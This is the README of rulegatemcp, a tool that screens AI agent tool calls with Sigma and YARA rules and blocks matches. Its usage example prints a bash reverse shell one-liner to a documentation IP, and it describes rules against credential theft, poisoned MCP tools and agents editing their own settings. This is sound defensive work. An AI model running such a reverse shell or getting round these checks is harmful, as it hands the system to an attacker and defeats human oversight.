<p align="center">
  <img src="assets/rulegatemcp-logo.jpg" alt="rulegatemcp" width="480">
</p>

<p align="center">Sigma and YARA rules as a gate for AI agents.</p>

---

rulegatemcp checks what an AI agent is about to do, in the Claude Code terminal or through any local MCP server. It turns each tool call into the events that Sigma rules already describe, scans file contents with YARA, and blocks the call when a serious rule matches.

There is no new policy language and no model in the loop. The rules a SOC already trusts decide what an agent may do.

> Use it only on systems you own or are authorized to protect.

```mermaid
flowchart LR
    A["Agent"] -->|command, file, tool call| G["rulegatemcp"]
    G -->|allowed| S["Terminal or MCP server"]
    G -->|blocked, with the reason| A
    R["Sigma: commands, files,<br/>registry, URLs<br/>YARA: contents"] --> G
    G -.-> L["events.jsonl<br/>for your SIEM"]
```

## Install

Requires Git and Python 3.11+. It installs two dependencies, PyYAML and yara-x. All rules are included.

```bash
git clone https://github.com/delriscotechnologies/rulegatemcp.git
cd rulegatemcp
python3 -m venv .venv
.venv/bin/python -m pip install .
```

```powershell
git clone https://github.com/delriscotechnologies/rulegatemcp.git
cd rulegatemcp
py -3 -m venv .venv
.\.venv\Scripts\python.exe -m pip install .
```

### Claude Code

Requires version 2.1.332 or later. Add this to `~/.claude/settings.json`, with the full path to rulegatemcp. On Windows, write it as `C:\\path\\to\\rulegatemcp\\.venv\\Scripts\\rulegatemcp.exe`.

```json
{
  "hooks": {
    "PreToolUse": [
      {
        "matcher": "^(Bash|PowerShell|Monitor|Read|Write|Edit|MultiEdit|NotebookEdit|WebFetch|mcp__.*)$",
        "hooks": [
          {
            "type": "command",
            "command": "/path/to/rulegatemcp/.venv/bin/rulegatemcp",
            "args": ["hook"],
            "timeout": 30,
            "onFailure": "block"
          }
        ]
      }
    ],
    "PreSkillShellCommand": [
      {
        "matcher": "Bash|PowerShell",
        "hooks": [
          {
            "type": "command",
            "command": "/path/to/rulegatemcp/.venv/bin/rulegatemcp",
            "args": ["hook"],
            "timeout": 30,
            "onFailure": "block"
          }
        ]
      }
    ]
  }
}
```

Both events are needed: commands that a skill runs while it loads do not fire `PreToolUse`. `onFailure` matters too: without it, Claude Code runs the command when the hook fails to start.

To try it without blocking anything, use `"args": ["hook", "--audit"]` and look for `would_block` in the log.

### Any MCP client

Put it in front of a server. Everything after `--` is the original command:

```json
{
  "mcpServers": {
    "files": {
      "command": "/path/to/rulegatemcp/.venv/bin/rulegatemcp",
      "args": [
        "run", "files", "--",
        "npx", "-y", "@modelcontextprotocol/server-filesystem", "/path/to/project"
      ]
    }
  }
}
```

## What it does

1. Splits shell commands into the processes they would start, and checks each one.
2. Checks written paths, registry changes, URLs, secrets and credential files.
3. Scans file contents with YARA.
4. Stops the agent from editing its own settings or those of rulegatemcp.
5. Writes every decision to `~/.rulegatemcp/events.jsonl`, with the session, the time it took, the rule, its author and its ATT&CK tags.

In front of an MCP server it also pins each tool definition, hides tools that change later or carry hidden instructions, and scans results before the agent reads them.

| Tool call | Checked as |
| --- | --- |
| Shell command | Sigma `process_creation`, plus `auditd` on Linux and `ps_script` on Windows |
| `reg.exe`, `setx`, `Set-ItemProperty` | Sigma `registry_set`, `registry_delete` |
| Path that is not a read | Sigma `file_event` |
| URL | Sigma `proxy` |
| MCP tool definition, call, result | Sigma `tool_definition`, `tool_call`, `tool_result` (product `mcp`) |
| File contents, MCP calls and results | YARA |

## Rules

Every included rule blocks. Most were picked because they catch Atomic Red Team tests and rarely touch everyday commands. A few, such as the reverse shell rules, were added by hand.

| Folder | Rules | Source |
| --- | --- | --- |
| `rules/linux` | 19 | Own Sigma rules for Linux attacks |
| `rules/mcp` | 7 | Own Sigma rules for agents: changed or poisoned tools, secrets, credential files, cloud metadata, autostart files, tampering with settings |
| `rules/sigmahq` | 25 Linux, 100 Windows | [SigmaHQ](https://github.com/SigmaHQ/sigma), unmodified |
| `rules/yara` | 100 | [signature-base](https://github.com/Neo23x0/signature-base), unmodified |

Add the full collections, or your own rules, with `--rules` and `--yara`.

| Sigma support | |
| --- | --- |
| Modifiers | `contains`, `startswith`, `endswith`, `all`, `re` with `i`, `m`, `s`, `cased`, `exists`, `windash`, `wide`, `utf16le`, `base64`, `base64offset` |
| Conditions | `and`, `or`, `not`, parentheses, `1 of`, `all of`, `them` |
| Not supported | Other modifiers, such as `cidr` and `fieldref`, and correlation rules |

A rule that cannot be loaded is skipped and named when rulegatemcp starts. With `--strict` it refuses to start.

## Usage

Try a command without running it:

```bash
.venv/bin/rulegatemcp check 'bash -i >& /dev/tcp/203.0.113.5/4444 0>&1'
```

```text
rulegatemcp: 51 Sigma rules, 100 YARA rules, 0 skipped
high          Suspicious Reverse Shell Command Line  [738d9bcf-6999-4fdb-b4ac-3033037db8ab]
block
```

| Command or option | Purpose |
| --- | --- |
| `hook` | Answers a Claude Code hook |
| `run NAME -- COMMAND` | Wraps an MCP server |
| `check TEXT` | Shows the rules a shell command would hit; exits 1 if blocked |
| `rules` | Lists the active rules and whether each one blocks |
| `approve NAME` | Shows what changed in the tools of a server |
| `approve NAME TOOL` | Accepts the change of one tool |
| `--audit` | Logs what would be blocked, and blocks nothing |
| `--strict` | Refuses to start if a rule cannot be loaded |
| `--rules PATH`, `--yara PATH` | Adds a rule file or folder; repeatable |
| `--exclude ID` | Ignores a Sigma ID or a YARA name; repeatable |
| `--block-at LEVEL` | Lowest level that blocks among the rules you add; default `high` |
| `--version` | Prints the version and exits |

YARA rules that you add block from score 75 up. Rules without a score count as 75.

## How it was built

1. **Collect.** Public attack tests, everyday commands, SigmaHQ and signature-base.
2. **Replay.** Each command was turned into events and checked against every rule, without running it.
3. **Select.** The rules that caught the most attacks and touched the fewest everyday commands stayed.
4. **Fill the gaps.** SigmaHQ caught few of the Linux tests, so 19 own rules were written for them.
5. **Verify.** The engine was compared with pySigma, and the gate was run with Claude Code and two official MCP servers.

This is what happens to the 1,745 Atomic Red Team tests:

<p align="center"><img src="assets/rulegatemcp-sankey.svg" alt="Sankey diagram: of 1,745 Atomic Red Team tests, own rules block 131, SigmaHQ and YARA block 586, and 1,028 pass" width="820"></p>

## Measured

Commands and files were evaluated, not executed.

| Blocked | Linux | Windows |
| --- | --- | --- |
| Atomic Red Team tests | 164 of 423 (39%) | 553 of 1,322 (42%) |
| MITRE Caldera abilities, not used to pick rules | 4 of 73 (5%) | 41 of 152 (27%) |
| Everyday commands | 97 of 41,844 (0.2%) | 14 of 11,743 (0.1%) |
| Scripts from public repositories | 15 of 309 (5%) | 7 of 246 (3%) |

Rules were chosen with Atomic Red Team, so the Caldera row is the fairer guide to unknown attacks. Many tests that pass are plain commands such as `whoami` or `ls`. Everyday commands leave out tldr pages about attack tools.

| YARA rules | Files flagged |
| --- | --- |
| Public webshells and attack scripts | 968 of 2,056 (47%); the full signature-base flags 1,017 |
| Ordinary source and text files | 0 of 24,558 |

The Sigma engine gave the same answer as the official pySigma SQLite backend on all 1,490 SigmaHQ process and file rules compared, over 17,313 events.

## Scope and limits

| Limit | Detail |
| --- | --- |
| Inferred, not observed | It reads the command and works out what it would start. It does not see what the system really runs. |
| Not a sandbox | Most attacks above were not blocked. Keep least privilege and isolation. |
| Setup work | Writing to `.bashrc`, `authorized_keys`, `/etc/systemd/system` or Git hooks is blocked, even when you asked for it. |
| First use is trusted | Pinning detects changes, not a server that was malicious from day one. |
| Injected text in results | YARA scans results, but text that tries to persuade the model is not detected. |
| Very long scripts | More than 5,000 commands in one call are blocked without evaluation. |
| Transport | `run` wraps local stdio servers. Calls to remote servers are checked only through the Claude Code hook. |
| Other agents | The built-in terminal is covered in Claude Code only. Other clients are covered through MCP. |
| Claude Code results | The hook runs before each call, so command output and file contents that are read are not scanned. |
| Speed | The hook adds about a quarter of a second to each call, measured on Linux. |
| Windows and macOS | Tested in CI on Linux, Windows and macOS. macOS uses the Linux rules. |

## License

Code and own rules: [MIT](LICENSE). Rules in `rules/sigmahq` and `rules/yara` belong to their authors under the [Detection Rule License 1.1](https://github.com/SigmaHQ/Detection-Rule-License). This project is not affiliated with SigmaHQ or signature-base. See [SECURITY.md](SECURITY.md) to report a vulnerability.
